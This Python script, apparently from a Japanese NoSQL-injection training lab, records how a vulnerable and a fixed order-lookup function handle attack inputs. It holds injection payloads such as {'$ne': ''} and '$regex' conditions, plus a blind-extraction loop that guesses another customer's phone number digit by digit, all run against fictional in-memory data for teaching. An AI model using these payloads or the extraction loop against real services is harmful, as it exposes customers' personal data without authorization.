"""Lab51 の注文の確認を、直す前（exercise.py）と直した後（solution.py）で動かして記録する。

  normal … 自分の注文番号と電話番号を送ったとき
  ne     … 他人の注文番号と、電話番号の欄に {"$ne": ""} を送ったとき
  regex  … 電話番号の欄に {"$regex": "^0"} のような条件を送り、見えた・見えないで 1 文字ずつ当てたとき
検索は手元のメモリの中の架空の注文にだけ行う（通信はしない）。結果は videos/recorded/lab51.json。

    python3 -I videos/scripts/record-lab51.py
"""
import importlib.util
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "labs" / "lab51_nosql_injection"
OUT = ROOT / "videos" / "recorded" / "lab51.json"
sys.path.insert(0, str(LAB))
from _db import ORDERS  # noqa: E402


def load(name):
    spec = importlib.util.spec_from_file_location(f"lab51_{name}", LAB / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def run(lookup, body):
    before = len(ORDERS.queries)
    res = lookup(body)
    query = ORDERS.queries[before] if len(ORDERS.queries) > before else None
    return {"sent": json.dumps(body, ensure_ascii=False), "query": json.dumps(query, ensure_ascii=False) if query else None, "response": res}


def guess_phone(lookup, order_no):
    """見えた（200）か見えない（404）かだけを手がかりに、電話番号を先頭から 1 文字ずつ当てる。"""
    known, tries, steps = "", 0, []
    while True:
        for d in "0123456789":
            tries += 1
            r = lookup({"order_no": order_no, "phone": {"$regex": f"^{known}{d}"}})
            if r["status"] == 200:
                known += d
                steps.append({"pattern": f"^{known}", "tries": tries})
                break
        else:
            return {"order_no": order_no, "phone": known, "tries": tries, "steps": steps}


record = {}
for name in ("exercise", "solution"):
    f = load(name).lookup_order
    record[name] = {
        "normal": run(f, {"order_no": "A-1003", "phone": "07000003333"}),
        "ne": run(f, {"order_no": "A-1001", "phone": {"$ne": ""}}),
        "regex1": run(f, {"order_no": "A-1002", "phone": {"$regex": "^0"}}),
        "literal": run(f, {"order_no": "A-1002", "phone": "^0"}),
        "guess": guess_phone(f, "A-1002"),
    }
OUT.write_text(json.dumps(record, ensure_ascii=False, indent=2) + "\n")
print(OUT.read_text())
